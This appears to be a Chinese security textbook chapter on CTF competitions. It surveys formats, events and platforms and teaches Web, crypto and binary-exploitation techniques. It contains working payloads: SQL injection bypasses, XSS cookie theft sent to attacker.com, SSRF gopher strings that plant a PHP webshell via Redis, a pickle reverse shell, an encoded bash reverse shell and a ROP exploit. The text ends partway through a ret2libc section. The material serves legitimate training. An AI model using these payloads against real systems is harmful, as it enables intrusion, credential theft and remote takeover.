---
title: "CTF 竞赛实战"
author: AXFCVD
difficulty: ⭐⭐⭐⭐
type: 综合创新型
file_size: 75777 bytes
last_updated: 2026-06-21
---
# 第15章 CTF竞赛实战

> **难度等级**：⭐⭐⭐⭐ | 综合创新型
> **前置知识**：第7章（Web安全攻防）、第9章（漏洞利用实战）、第10章（后渗透与横向移动）
> **预计阅读时间**：120分钟

CTF（Capture The Flag，夺旗赛）是信息安全领域最核心的实战训练方式。通过竞赛形式，参赛者需要在限定时间内解决涵盖Web安全、密码学、二进制漏洞利用、逆向工程、杂项分析等多个方向的安全挑战题目。CTF不仅是检验安全技能的试金石，更是通往安全研究员、渗透测试工程师等职业的重要路径。

本章将系统介绍CTF竞赛体系，深入讲解各类型题目的解题方法与套路，并通过经典真题精讲帮助读者建立完整的CTF知识框架。

---
## 引子：一场CTF比赛如何改变一个安全工程师的命运

2019年DEF CON CTF决赛现场，一支名为"腾讯eee"的中国战队首次闯入了这个被称为"黑客世界杯"的顶级赛事决赛圈。队中的核心成员后来回忆说："CTF彻底改变了我的职业轨迹。从一开始连SQL注入都写不出来，到后来在国际舞台上与全球顶尖黑客同场竞技，CTF给了我一个系统化的成长路径。"

CTF不只是"解题游戏"——它是信息安全领域最有效的实战训练方式。从Web到密码学、从二进制到逆向工程，CTF覆盖了安全攻防的方方面面。更重要的是，CTF培养的是一种思维方式：面对未知问题，如何系统分析、快速定位、精准突破。本章将带你走进CTF的世界。

---

## 本章你将学到

- CTF竞赛体系（Jeopardy、Attack-Defense等模式）与主流赛事推荐
- Web安全、密码学、逆向工程、Pwn、Misc五大方向的解题方法论
- 经典CTF真题的详细解题思路与代码实现
- CTF学习路线规划与团队协作技巧

---


## 15.1 从参赛到获奖——CTF竞赛体系与赛事推荐

### 15.1.1 CTF竞赛的历史与演变

CTF竞赛起源于1996年的DEF CON黑客大会，最初只是黑客社区的非正式切磋活动。经过近三十年的发展，CTF已经成为全球范围内最成熟、最受认可的信息安全竞赛形式。

**CTF的发展历程：**

| 时期 | 阶段 | 特征 |
|------|------|------|
| 1996-2000 | 萌芽期 | DEF CON CTF开创，Jeopardy赛制确立 |
| 2001-2005 | 成长期 | 全球各地开始举办区域性CTF赛事 |
| 2006-2010 | 发展期 | 在线CTF平台兴起，Attack-Defense赛制成熟 |
| 2011-2015 | 繁荣期 | 国内CTF赛事爆发，高校CTF生态形成 |
| 2016-至今 | 成熟期 | 赛事体系完善，与产业界深度融合 |

### 15.1.2 CTF赛制分类

**1. Jeopardy（解题模式）**

最常见的CTF赛制。题目按类别分组（Web、Crypto、Pwn、Reverse、Misc等），每个题目有固定分值。参赛队伍通过解题获取flag来积累分数。

```
特点：
- 适合新手入门
- 题目独立，可选择性攻克
- 比赛期间排名实时更新
- 部分赛事采用动态分值（解题人数越多，分值越低）
```

**2. Attack & Defense（攻防模式）**

每个队伍维护自己的服务（通常运行在虚拟机中），同时需要攻击其他队伍的服务获取flag。

```
特点：
- 考验综合能力（攻击+防御+运维）
- 实时对抗，节奏紧张
- 需要快速定位漏洞并编写自动化exploit
- 常见于DEF CON预选赛等高水平赛事
```

**3. King of the Hill（抢占模式）**

多个队伍争夺对同一目标机器的控制权，持续占领时间越长得分越多。

```
特点：
- 强调持久化和权限维持
- 需要快速提权和植入后门
- 考验对抗其他队伍的防御能力
```

**4. 混合赛制**

现代大型CTF赛事常采用混合赛制，例如：
- 预选赛采用Jeopardy，决赛采用Attack & Defense
- Jeopardy中穿插实时挑战（Live Challenge）
- 引入动态评分和血题奖励机制

### 15.1.3 国内外顶级CTF赛事推荐

**国际顶级赛事：**

| 赛事名称 | 主办方 | 赛制 | 特点 |
|----------|--------|------|------|
| DEF CON CTF | DEF CON | A&D | 全球最高水平二进制CTF |
| Google CTF | Google | Jeopardy | 高质量题目，含在线预选 |
| Plaid CTF | PPP战队 | Jeopardy | 题目难度极高 |
| HITCON CTF | HITCON | Jeopardy/A&D | 台湾顶级安全会议赛事 |
| ASIS CTF | ASIS | Jeopardy | 伊朗知名国际CTF |
| SECCON CTF | SECCON | Jeopardy | 日本代表性CTF |

**国内重点赛事：**

| 赛事名称 | 主办方 | 特点 |
|----------|--------|------|
| 网鼎杯 | 公安部 | 国家级网络安全赛事 |
| 强网杯 | 国家互联网应急中心 | 国内最高规格CTF之一 |
| CISCN（全国大学生信息安全竞赛） | 教育部 | 高校CTF标杆赛事 |
| XCTF联赛 | 紫金山实验室 | 国内最大CTF联赛体系 |
| DASCTF | 数字联盟 | 月赛制，新手友好 |
| 0CTF/TCTF | 腾讯安全 | 含国际赛道 |

**在线训练平台：**

| 平台 | 地址 | 特点 |
|------|------|------|
| BUUCTF | buuoj.cn | 国内最大CTF刷题平台 |
| CTFHub | ctfhub.com | 系统化学习路径 |
| picoCTF | picoctf.org | 卡内基梅隆大学，新手友好 |
| Hack The Box | hackthebox.eu | 综合渗透训练 |
| OverTheWire | overthewire.org | 经典Wargame |
| CryptoHack | cryptohack.org | 密码学专项训练 |
| Reversing.Kr | reversing.kr | 逆向工程专项 |

### 15.1.4 CTF组队与分工建议

一个标准的CTF战队通常由3-5人组成，建议分工如下：

```
角色分配：
├── Web选手（1-2人）
│   负责Web安全类题目
│   熟悉常见Web漏洞和利用技巧
│
├── Pwn选手（1人）
│   负责二进制漏洞利用题目
│   精通栈溢出、堆利用等技术
│
├── Crypto选手（0-1人）
│   负责密码学类题目
│   熟悉各类密码算法及其攻击方法
│
├── Reverse选手（0-1人）
│   负责逆向工程类题目
│   熟练使用IDA Pro等逆向工具
│
└── Misc选手（0-1人）
    负责杂项类题目（隐写、取证、编码等）
    通常兼任队伍的工具开发角色
```

### 15.1.5 CTF学习路径规划

```
入门阶段（0-3个月）：
├── 学习Linux基础和网络基础
├── 完成picoCTF等入门级CTF
├── 学习Python脚本编写
└── 熟悉Burp Suite等基础工具

进阶阶段（3-12个月）：
├── 选择1-2个方向深入学习
├── 刷BUUCTF等平台的入门/进阶题目
├── 阅读CTF Writeup学习解题思路
└── 开始参加校级/区域级CTF比赛

竞赛阶段（12个月以上）：
├── 组建战队参加全国性CTF赛事
├── 深入研究特定方向的高级技术
├── 参与出题和社区贡献
└── 持续跟踪安全研究前沿
```

---

## 15.2 Web类题型——SQL注入、XSS、SSRF、反序列化套路

Web类题目是CTF中最常见的题型之一，也是新手最容易上手的方向。Web题目通常考察对HTTP协议、Web应用漏洞的理解和利用能力。

### 15.2.1 SQL注入——永恒的经典

SQL注入在CTF中经久不衰，但竞赛中的注入题往往有各种限制条件，需要灵活变通。

**1. 基本注入检测流程**

```python
# SQL注入检测的基本思路
# 1. 判断注入类型
# 数字型注入
?id=1 AND 1=1  -- 正常
?id=1 AND 1=2  -- 异常

# 字符型注入
?id=1' AND '1'='1  -- 正常
?id=1' AND '1'='2  -- 异常

# 2. 判断列数（ORDER BY）
?id=1 ORDER BY 3  -- 正常
?id=1 ORDER BY 4  -- 异常 → 说明有3列

# 3. 判断回显位置（UNION SELECT）
?id=-1 UNION SELECT 1,2,3
```

**2. 过滤绕过技巧**

CTF题目通常会设置各种过滤规则，需要掌握绕过技巧：

```python
# 空格过滤绕过
?id=1/**/AND/**/1=1
?id=1%0aAND%0a1=1       # 换行符
?id=1%09AND%091=1       # 制表符
?id=1%0bAND%0b1=1       # 垂直制表符
?id=1%0cAND%0c1=1       # 换页符
?id=1%0dAND%0d1=1       # 回车符

# 关键字过滤绕过
?id=1 UNIunionON SELselectECT 1,2,3   # 双写绕过
?id=1 %55NION %53ELECT 1,2,3          # URL编码绕过
?id=1 UNION ALL SELECT 1,2,3           # 使用ALL绕过
?id=1 UNION SElEcT 1,2,3               # 大小写混合

# 引号过滤绕过
?id=1 AND 1=1                # 数字型不需要引号
?id=1 AND 0x31=0x31          # 十六进制编码
?id=1 AND char(49)=char(49)  # char函数

# 等号过滤绕过
?id=1 AND 1 LIKE 1
?id=1 AND 1 REGEXP 1
?id=1 AND 1 BETWEEN 0 AND 2
?id=1 AND 1 IN (1)
```

**3. 报错注入**

当页面会显示数据库错误信息时，可以利用报错注入：

```sql
-- extractvalue报错注入
?id=1 AND extractvalue(1,concat(0x7e,(SELECT database()),0x7e))
?id=1 AND extractvalue(1,concat(0x7e,(SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema=database()),0x7e))

-- updatexml报错注入
?id=1 AND updatexml(1,concat(0x7e,(SELECT database()),0x7e),1)

-- exp报错注入（MySQL 5.7以下）
?id=1 AND exp(~(SELECT * FROM (SELECT database()) a))

-- floor报错注入
?id=1 AND (SELECT 1 FROM (SELECT count(*),concat((SELECT database()),floor(rand(0)*2))x FROM information_schema.tables GROUP BY x)a)
```

**4. 盲注技术**

当页面不直接显示查询结果时，需要使用盲注：

```python
# 布尔盲注
import requests

def boolean_blind_inject(url):
    result = ""
    for i in range(1, 100):
        low, high = 32, 127
        while low < high:
            mid = (low + high) // 2
            # 二分法猜测字符
            payload = f"1' AND ascii(substr((SELECT database()),{i},1))>{mid}-- "
            r = requests.get(url, params={"id": payload})
            if "正常内容" in r.text:
                low = mid + 1
            else:
                high = mid
        if low == 32:
            break
        result += chr(low)
        print(f"[+] Found: {result}")
    return result

# 时间盲注
def time_blind_inject(url):
    result = ""
    for i in range(1, 100):
        low, high = 32, 127
        while low < high:
            mid = (low + high) // 2
            payload = f"1' AND IF(ascii(substr((SELECT database()),{i},1))>{mid},sleep(0.5),0)-- "
            start = time.time()
            r = requests.get(url, params={"id": payload})
            elapsed = time.time() - start
            if elapsed > 0.5:
                low = mid + 1
            else:
                high = mid
        if low == 32:
            break
        result += chr(low)
        print(f"[+] Found: {result}")
    return result
```

**5. 堆叠注入与二次注入**

```sql
-- 堆叠注入（支持多语句执行时）
?id=1; INSERT INTO users VALUES('admin','hacked')

-- 二次注入（利用程序逻辑漏洞）
-- 1. 注册用户名: admin'-- 
-- 2. 修改密码时，SQL变成:
-- UPDATE users SET password='newpass' WHERE username='admin'-- '
-- 3. 实际修改了admin的密码
```

### 15.2.2 XSS（跨站脚本攻击）

**1. XSS类型与利用场景**

```
反射型XSS：payload在URL参数中，需要诱导用户点击
存储型XSS：payload存储在服务器端，影响所有访问者
DOM型XSS：payload在前端JavaScript中处理，不经过服务器
```

**2. CTF中XSS的常见考察点**

```javascript
// CSP绕过
// 常见的CSP策略及绕过方法

// 1. script-src 'self' - 利用JSONP回调
// 如果目标站点有JSONP接口，可以构造：
<script src="https://target.com/api/jsonp?callback=alert(1)//"></script>

// 2. script-src 'unsafe-inline' - 直接内联脚本
<script>alert(1)</script>

// 3. script-src 'nonce-xxx' - 需要获取nonce值
// 如果nonce可预测或可通过某些方式泄露
<script nonce="abc123">alert(1)</script>

// 4. base-uri缺失 - 劫持相对路径
<base href="https://attacker.com/">
// 后续的相对路径资源将从attacker.com加载

// XSS数据外带
// 获取cookie并外带
<script>
fetch('https://attacker.com/steal?cookie='+document.cookie)
</script>

// 获取页面内容
<script>
fetch('/admin/page')
  .then(r => r.text())
  .then(d => fetch('https://attacker.com/steal?data='+btoa(d)))
</script>
```

**3. XSS Filter Bypass技巧**

```javascript
// 标签过滤绕过
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<details open ontoggle=alert(1)>
<marquee onstart=alert(1)>
<video><source onerror=alert(1)>
<body onload=alert(1)>
<input onfocus=alert(1) autofocus>
<textarea onfocus=alert(1) autofocus>
<select onfocus=alert(1) autofocus>
<keygen onfocus=alert(1) autofocus>

// 事件处理器绕过
<img src=x onerror="&#97;lert(1)">
<img src=x onerror="eval(atob('YWxlcnQoMSk='))">
<img src=x onerror="window['al'+'ert'](1)">

// JavaScript伪协议
<a href="javascript:alert(1)">click</a>
<iframe src="javascript:alert(1)">
```

### 15.2.3 SSRF（服务端请求伪造）

SSRF是CTF Web题目的高频考点，通常用于探测内网服务或读取服务器本地文件。

**1. SSRF基础利用**

```python
# 读取本地文件
?url=file:///etc/passwd
?url=file:///proc/self/cmdline
?url=file:///proc/self/fd/0

# 探测内网服务
?url=http://127.0.0.1:80
?url=http://127.0.0.1:3306  # MySQL
?url=http://127.0.0.1:6379  # Redis
?url=http://192.168.1.1:8080  # 内网服务

# dict协议（常用于Redis未授权访问）
?url=dict://127.0.0.1:6379/info
?url=dict://127.0.0.1:6379/config/set,dbfilename,shell.php
?url=dict://127.0.0.1:6379/set,webshell,"<?php eval($_POST['cmd']);?>"
?url=dict://127.0.0.1:6379/save

# gopher协议（万能协议）
?url=gopher://127.0.0.1:6379/_*3%0d%0a$3%0d%0aset%0d%0a$1%0d%0a1%0d%0a$34%0d%0a%0a%0a<?php eval($_POST['cmd']);?>%0a%0a%0d%0a*4%0d%0a$6%0d%0aconfig%0d%0a$3%0d%0aset%0d%0a$10%0d%0adbfilename%0d%0a$9%0d%0ashell.php%0d%0a*1%0d%0a$4%0d%0asave%0d%0a
```

**2. SSRF过滤绕过**

```python
# IP地址变形
?url=http://0x7f.0x00.0x00.0x01  # 十六进制
?url=http://2130706433            # 十进制
?url=http://0177.0.0.1            # 八进制
?url=http://127.1                 # 省略写法
?url=http://0                    # 0.0.0.0的简写
?url=http://[::1]                # IPv6

# 302跳转绕过
?url=http://attacker.com/redirect.php  # 302跳转到内网

# DNS Rebinding
# 第一次解析返回正常IP，第二次解析返回127.0.0.1
# 可以使用rbndr.us等服务

# URL解析差异
?url=http://127.0.0.1@attacker.com  # @前面的部分被当作用户名
?url=http://attacker.com#@127.0.0.1  # 利用URL片段
?url=http://127。0。0。1  # 全角字符
```

### 15.2.4 反序列化漏洞

**1. PHP反序列化**

```php
<?php
// PHP反序列化基础
class User {
    public $name;
    public $role;
    
    public function __destruct() {
        if ($this->role === 'admin') {
            echo "Admin operations executed: " . $this->name;
            // 这里可能触发危险操作
            system($this->name);  // 危险：执行系统命令
        }
    }
}

// 构造恶意序列化数据
$payload = new User();
$payload->name = "cat /flag";
$payload->role = "admin";
echo serialize($payload);
// 输出: O:4:"User":2:{s:4:"name";s:8:"cat /flag";s:4:"role";s:5:"admin";}
?>

<!-- PHP魔术方法（漏洞触发点） -->
__construct()    # 对象创建时调用
__destruct()     # 对象销毁时调用
__toString()     # 对象被当作字符串时调用
__wakeup()       # unserialize()时调用
__call()         # 调用不存在的方法时调用
__get()          # 访问不存在的属性时调用
__set()          # 给不存在的属性赋值时调用
__invoke()       # 对象被当作函数调用时
```

**2. POP链构造**

```php
<?php
// POP链（Property Oriented Programming Chain）
// 通过魔术方法的链式调用，实现从反序列化到危险操作的过程

class Logger {
    public $logFile;
    public $content;
    
    public function __destruct() {
        file_put_contents($this->logFile, $this->content);
    }
}

class User {
    public $name;
    
    public function __toString() {
        // 当对象被当作字符串使用时触发
        return $this->name;
    }
}

class Admin {
    public $cmd;
    
    public function __invoke() {
        // 当对象被当作函数调用时触发
        return system($this->cmd);
    }
}

// 构造POP链：Logger.__destruct -> file_put_contents -> Admin.__invoke
// 利用PHP的类型混淆特性

// 简化版本：直接利用已知类
class Vulnerable {
    public $cmd = "cat /flag";
    
    public function __destruct() {
        eval($this->cmd);
    }
}

echo urlencode(serialize(new Vulnerable()));
?>
```

**3. Java反序列化**

```java
// Java反序列化漏洞通常利用Apache Commons Collections等库
// 使用ysoserial工具生成payload

// 常见的利用链：
// CommonsCollections1-7
// Fastjson
// Jackson
// Shiro (rememberMe Cookie)

// 使用ysoserial生成payload：
// java -jar ysoserial.jar CommonsCollections5 "bash -c {echo,YmFzaCAtaSA+JiAvZGV2L3RjcC8xMjcuMC4wLjEvOTk5OSAwPiYx}|{base64,-d}|{bash,-i}" | base64

// Shiro反序列化
// Shiro使用AES-CBC加密rememberMe Cookie
// 默认密钥: kPH+bIxk5D2deZiIxcaaaA==
// 构造恶意Cookie后，服务端解密并反序列化
```

**4. Python反序列化**

```python
import pickle
import os

# Python pickle反序列化漏洞
class Exploit:
    def __reduce__(self):
        # __reduce__方法控制反序列化时的行为
        return (os.system, ('cat /flag',))

payload = pickle.dumps(Exploit())
print(payload)  # 发送给目标程序进行反序列化

# 更复杂的利用
import base64

class ReverseShell:
    def __reduce__(self):
        return (os.system, (
            'bash -c "bash -i >& /dev/tcp/attacker.com/9999 0>&1"',
        ))

print(base64.b64encode(pickle.dumps(ReverseShell())))
```

### 15.2.5 其他Web题高频考点

```yaml
# 1. 文件上传漏洞
常见绕过方式：
- Content-Type修改
- 文件头伪造（GIF89a）
- .htaccess上传
- %00截断
- 双写绕过（.pphphp）
- 图片马（exiftool注入代码）

# 2. 文件包含漏洞
LFI（本地文件包含）：
- php://filter/convert.base64-encode/resource=index.php
- php://input + POST数据
- /proc/self/environ（环境变量注入）
- 日志文件包含（access.log / error.log）

RFI（远程文件包含）：
- http://attacker.com/shell.txt
- 需要 allow_url_include=On

# 3. XXE（XML外部实体注入）
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>

# 4. 命令注入
; cat /flag
| cat /flag
|| cat /flag
& cat /flag
&& cat /flag
`cat /flag`
$(cat /flag)
cat${IFS}/flag
cat$IFS$9/flag
{cat,/flag}

# 5. JWT安全
- 算法混淆（RS256改HS256）
- 密钥爆破（弱密钥）
- None算法攻击
- kid参数注入
```

---

## 15.3 Crypto类题型——古典密码、RSA攻击、AES模式利用

密码学是CTF中最具数学深度的方向。本节涵盖从古典密码到现代密码算法的常见攻击方法。

### 15.3.1 古典密码

**1. 凯撒密码与变体**

```python
# 凯撒密码：每个字母移动固定位数
def caesar_decrypt(ciphertext, shift):
    result = ""
    for c in ciphertext:
        if c.isalpha():
            base = ord('A') if c.isupper() else ord('a')
            result += chr((ord(c) - base - shift) % 26 + base)
        else:
            result += c
    return result

# 穷举所有可能的位移
def caesar_brute_force(ciphertext):
    for shift in range(26):
        print(f"Shift {shift}: {caesar_decrypt(ciphertext, shift)}")

# ROT13：凯撒密码的特殊情况（位移13位）
import codecs
plaintext = "Hello World"
ciphertext = codecs.encode(plaintext, 'rot_13')
# 解密：再次ROT13即可
```

**2. 维吉尼亚密码**

```python
# 维吉尼亚密码：多表替换密码
def vigenere_decrypt(ciphertext, key):
    result = ""
    key_len = len(key)
    key_idx = 0
    for c in ciphertext:
        if c.isalpha():
            base = ord('A') if c.isupper() else ord('a')
            shift = ord(key[key_idx % key_len].lower()) - ord('a')
            result += chr((ord(c) - base - shift) % 26 + base)
            key_idx += 1
        else:
            result += c
    return result

# 已知明文攻击：如果有部分明文，可以直接推导密钥
def vigenere_known_plaintext(ciphertext, known_plaintext):
    key = ""
    for i in range(len(known_plaintext)):
        if known_plaintext[i].isalpha():
            base = ord('A') if ciphertext[i].isupper() else ord('a')
            shift = (ord(ciphertext[i]) - ord(known_plaintext[i])) % 26
            key += chr(shift + ord('a'))
    return key

# 频率分析攻击
from collections import Counter
def frequency_analysis(ciphertext):
    # 英文字母频率排序: E T A O I N S H R D L C U M W F G Y P B V K J X Q Z
    english_freq = "ETAOINSHRDLCUMWFGYPBVKJXQZ"
    cleaned = ''.join(c.upper() for c in ciphertext if c.isalpha())
    freq = Counter(cleaned)
    most_common = ''.join(c for c, _ in freq.most_common())
    return most_common, english_freq
```

**3. 栅栏密码**

```python
# 栅栏密码：将明文按Z字形排列
def rail_fence_decrypt(ciphertext, rails):
    n = len(ciphertext)
    # 创建矩阵
    fence = [['\n'] * n for _ in range(rails)]
    # 标记填充位置
    direction = False
    row, col = 0, 0
    for i in range(n):
        if row == 0 or row == rails - 1:
            direction = not direction
        fence[row][col] = '*'
        col += 1
        row += 1 if direction else -1
    
    # 填充密文
    idx = 0
    for i in range(rails):
        for j in range(n):
            if fence[i][j] == '*':
                fence[i][j] = ciphertext[idx]
                idx += 1
    
    # 读取明文
    result = ""
    direction = False
    row, col = 0, 0
    for i in range(n):
        if row == 0 or row == rails - 1:
            direction = not direction
        result += fence[row][col]
        col += 1
        row += 1 if direction else -1
    return result

# 穷举栅栏数
def rail_fence_brute_force(ciphertext):
    for rails in range(2, len(ciphertext)):
        print(f"Rails {rails}: {rail_fence_decrypt(ciphertext, rails)}")
```

**4. 培根密码与Playfair密码**

```python
# 培根密码：用AB两种字母编码
bacon_dict = {
    'A': 'AAAAA', 'B': 'AAAAB', 'C': 'AAABA', 'D': 'AAABB', 'E': 'AABAA',
    'F': 'AABAB', 'G': 'AABBA', 'H': 'AABBB', 'I': 'ABAAA', 'J': 'ABAAB',
    'K': 'ABABA', 'L': 'ABABB', 'M': 'ABBAA', 'N': 'ABBAB', 'O': 'ABBBA',
    'P': 'ABBBB', 'Q': 'BAAAA', 'R': 'BAAAB', 'S': 'BAABA', 'T': 'BAABB',
    'U': 'BABAA', 'V': 'BABAB', 'W': 'BABBA', 'X': 'BABBB', 'Y': 'BBAAA',
    'Z': 'BBAAB'
}
bacon_decode = {v: k for k, v in bacon_dict.items()}

def bacon_decrypt(ciphertext):
    ciphertext = ciphertext.upper().replace('A', 'A').replace('B', 'B')
    result = ""
    for i in range(0, len(ciphertext), 5):
        chunk = ciphertext[i:i+5]
        if chunk in bacon_decode:
            result += bacon_decode[chunk]
    return result
```

### 15.3.2 RSA攻击

RSA是CTF Crypto中最常见的考点。理解RSA的基本原理和各种攻击场景至关重要。

**1. RSA基础**

```python
# RSA加密原理
# 公钥: (n, e)，私钥: (n, d)
# 加密: c = m^e mod n
# 解密: m = c^d mod n
# 其中 n = p * q，p和q为大素数

from Crypto.PublicKey import RSA
from Crypto.Util.number import *

# 从公钥文件读取参数
def read_rsa_pubkey(pubkey_file):
    key = RSA.importKey(open(pubkey_file).read())
    return key.n, key.e

# 从私钥文件解密
def rsa_decrypt(ciphertext, privkey_file):
    key = RSA.importKey(open(privkey_file).read())
    n = key.n
    d = key.d
    m = pow(ciphertext, d, n)
    return long_to_bytes(m)
```

**2. 常见RSA攻击方法**

```python
from Crypto.Util.number import *
import gmpy2

# 攻击1：直接分解n（小素数）
def attack_small_factors(n, e, c):
    # 尝试分解n（适用于n较小或p、q较小的情况）
    # 使用factordb.com或yafu工具
    p = ...  # 分解得到的p
    q = n // p
    phi = (p - 1) * (q - 1)
    d = gmpy2.invert(e, phi)
    m = pow(c, d, n)
    return long_to_bytes(m)

# 攻击2：共模攻击（同一个n，不同的e加密同一个m）
def common_modulus_attack(n, e1, e2, c1, c2):
    # 如果gcd(e1, e2) == 1，则可以恢复明文
    # s1*e1 + s2*e2 = 1 (扩展欧几里得算法)
    g, s1, s2 = gmpy2.gcdext(e1, e2)
    # m = c1^s1 * c2^s2 mod n
    m = (pow(c1, s1, n) * pow(c2, s2, n)) % n
    return long_to_bytes(m)

# 攻击3：低加密指数攻击（e很小，如e=3）
def low_exponent_attack(e, c):
    # 当 m^e < n 时，可以直接开e次方根
    m = gmpy2.iroot(c, e)[0]
    return long_to_bytes(m)

# 广播攻击（同一明文用不同的n加密，e=3）
def broadcast_attack(pairs):
    # e个(n, c)对，使用中国剩余定理
    from sympy.ntheory.modular import crt
    ns = [pair[0] for pair in pairs]
    cs = [pair[1] for pair in pairs]
    m_cubed = crt(ns, cs)[0]
    m = gmpy2.iroot(m_cubed, 3)[0]
    return long_to_bytes(m)

# 攻击4：Wiener攻击（d较小）
def wiener_attack(n, e):
    # 当 d < n^0.25 / 3 时，可以使用连分数攻击
    from sympy import Rational
    
    def continued_fraction(n, e):
        cf = []
        while e:
            q = n // e
            cf.append(q)
            n, e = e, n - q * e
        return cf
    
    def convergents(cf):
        convs = []
        for i in range(len(cf)):
            num, den = 1, 0
            for j in range(i, -1, -1):
                num, den = cf[j] * num + den, num
            convs.append((num, den))
        return convs
    
    cf = continued_fraction(n, e)
    convs = convergents(cf)
    
    for k, d in convs:
        if k == 0:
            continue
        phi = (e * d - 1) // k
        # 检查是否为有效的phi
        b = n - phi + 1
        discriminant = b * b - 4 * n
        if discriminant >= 0:
            sqrt_d = gmpy2.isqrt(discriminant)
            if sqrt_d * sqrt_d == discriminant:
                p = (b + sqrt_d) // 2
                q = (b - sqrt_d) // 2
                if p * q == n:
                    return d
    return None

# 攻击5：dp/dq泄露
def dp_leak_attack(n, e, dp, c):
    # dp = d mod (p-1)
    for i in range(1, e):
        p_candidate = (e * dp - 1) // i + 1
        if n % p_candidate == 0:
            p = p_candidate
            q = n // p
            phi = (p - 1) * (q - 1)
            d = gmpy2.invert(e, phi)
            m = pow(c, d, n)
            return long_to_bytes(m)
    return None

# 攻击6：p和q相近（费马分解）
def fermat_factorization(n):
    a = gmpy2.isqrt(n) + 1
    b2 = a * a - n
    while not gmpy2.is_square(b2):
        a += 1
        b2 = a * a - n
    b = gmpy2.isqrt(b2)
    p = a + b
    q = a - b
    return int(p), int(q)
```

### 15.3.3 AES模式利用

**1. AES工作模式**

```python
from Crypto.Cipher import AES

# AES-ECB模式（电子密码本模式）
# 特点：相同明文块产生相同密文块
# 攻击：模式识别和分组分析
def ecb_detection(ciphertext):
    blocks = [ciphertext[i:i+16] for i in range(0, len(ciphertext), 16)]
    if len(blocks) != len(set(blocks)):
        return "使用ECB模式（存在重复块）"
    return "可能是CBC模式"

# ECB模式的字节翻转攻击（Bit-Flipping Attack）
def ecb_bit_flip(ciphertext, block_size=16):
    # 修改某个块中的字节，影响解密结果
    # 适用于需要篡改特定字段的场景
    pass

# AES-CBC模式
# 特点：使用IV和链式加密
# 攻击1：Padding Oracle攻击
# 攻击2：CBC字节翻转攻击

# Padding Oracle攻击原理
# 当服务器对不同padding错误返回不同响应时
# 可以逐字节恢复明文
def padding_oracle(oracle_func, ciphertext, block_size=16):
    """
    oracle_func(ciphertext) -> True/False (padding是否正确)
    """
    blocks = [ciphertext[i:i+block_size] 
              for i in range(0, len(ciphertext), block_size)]
    
    plaintext = b""
    for block_idx in range(1, len(blocks)):
        recovered = bytearray(block_size)
        target_block = blocks[block_idx - 1]
        cipher_block = blocks[block_idx]
        
        for byte_pos in range(block_size - 1, -1, -1):
            padding_byte = block_size - byte_pos
            
            # 构造前缀
            prefix = bytearray(block_size)
            for k in range(byte_pos + 1, block_size):
                prefix[k] = recovered[k] ^ padding_byte
            
            for guess in range(256):
                prefix[byte_pos] = guess
                test_cipher = bytes(prefix) + cipher_block
                
                if oracle_func(test_cipher):
                    recovered[byte_pos] = guess ^ padding_byte
                    break
        
        plaintext += bytes(recovered)
    
    # 去除PKCS7 padding
    pad_len = plaintext[-1]
    return plaintext[:-pad_len]

# CBC字节翻转攻击
def cbc_bit_flip(ciphertext, block_size=16):
    # C[i-1][j] XOR P[i][j] = P'[i][j] XOR C'[i-1][j]
    # 通过修改C[i-1]来篡改P[i]的对应字节
    # C'[i-1][j] = C[i-1][j] XOR P[i][j] XOR desired_byte
    pass
```

### 15.3.4 其他密码学考点

```python
# 1. 哈希长度扩展攻击
# 适用于使用 H(secret || message) 进行认证的场景
# 可以在不知道secret的情况下，构造 H(secret || message || padding || append)
# 工具：hash_extender, HashPump

# 2. 椭圆曲线密码学（ECC）
# 常见攻击：
# - 弱曲线参数
# - Pohlig-Hellman算法（当阶为光滑数时）
# - Smart攻击（当p-adic精度足够时）

# 3. 格密码基础
# LLL算法在CTF中的应用：
# - RSA背包问题
# - NTRU攻击
# - Hidden Number Problem
# 使用SageMath实现

# 4. 伪随机数生成器（PRNG）
# Mersenne Twister (MT19937) 状态恢复
# 当观察到足够多的输出（624个32位整数）时
# 可以完全恢复内部状态并预测后续输出

# 5. 离散对数问题
# 当p-1为光滑数时，可以使用Pohlig-Hellman算法
# 快速求解 g^x ≡ h (mod p) 中的x
```

---

## 15.4 Pwn类题型——栈溢出、格式化字符串、堆利用入门

Pwn是CTF中最具技术深度的方向，主要考察二进制漏洞的发现和利用能力。

### 15.4.1 栈溢出基础

**1. 栈溢出原理**

```
函数调用栈布局（从高地址到低地址）：
┌─────────────────────┐ 高地址
│    函数参数           │
├─────────────────────┤
│    返回地址 (RIP/EIP) │  ← 溢出目标1
├─────────────────────┤
│    保存的RBP/EBP      │  ← 溢出目标2
├─────────────────────┤
│    局部变量           │  ← 溢出起点
├─────────────────────┤
│    ...               │
└─────────────────────┘ 低地址
```

**2. 基本ROP利用**

```python
from pwn import *

# 关闭ASLR以便调试
# echo 0 > /proc/sys/kernel/randomize_va_space

# 简单的栈溢出利用
def basic_stack_overflow():
    elf = ELF('./vulnerable_binary')
    p = process('./vulnerable_binary')
    
    # 找到溢出偏移
    # 方法1：使用cyclic（De Bruijn序列）
    # p.sendline(cyclic(200))
    # 查看崩溃时的EIP/RIP值
    # offset = cyclic_find(0x6161616c)  # 替换为实际值
    
    # 方法2：手动计算
    offset = 72  # 从局部变量到返回地址的距离
    
    # ROP gadgets
    pop_rdi = 0x401233  # pop rdi; ret
    ret = 0x401016      # ret (栈对齐)
    system_addr = elf.symbols['system']
    bin_sh_addr = next(elf.search(b'/bin/sh'))
    
    # 构造ROP链
    payload = b'A' * offset
    payload += p64(pop_rdi)
    payload += p64(bin_sh_addr)
    payload += p64(ret)  # 栈对齐（某些系统需要）
    payload += p64(system_addr)
    
    p.sendline(payload)
    p.interactive()

# 64位程序利用特点
def x86_64_exploit():
    """
    64位与32位的主要区别：
    1. 前6个参数通过寄存器传递：RDI, RSI, RDX, RCX, R8, R9
    2. 返回地址为8字节
    3. 需要注意栈对齐（16字节对齐）
    """
    elf = ELF('./vuln_64')
    p = process('./vuln_64')
    
    offset = 72
    pop_rdi = 0x401233
    pop_rsi_r15 = 0x401231
    ret = 0x401016
    
    # 调用 system("/bin/sh")
    payload = b'A' * offset
    payload += p64(pop_rdi)
    payload += p64(next(elf.search(b'/bin/sh')))
    payload += p64(ret)
    payload += p64(elf.symbols['system'])
    
    p.sendline(payload)
    p.interactive()
```

**3. ret2libc利用**

```python
def ret2libc():
    """
    当程序中没有system函数和"/bin/sh"字符串时
    通过泄露libc地址来调用libc中的函数
    """
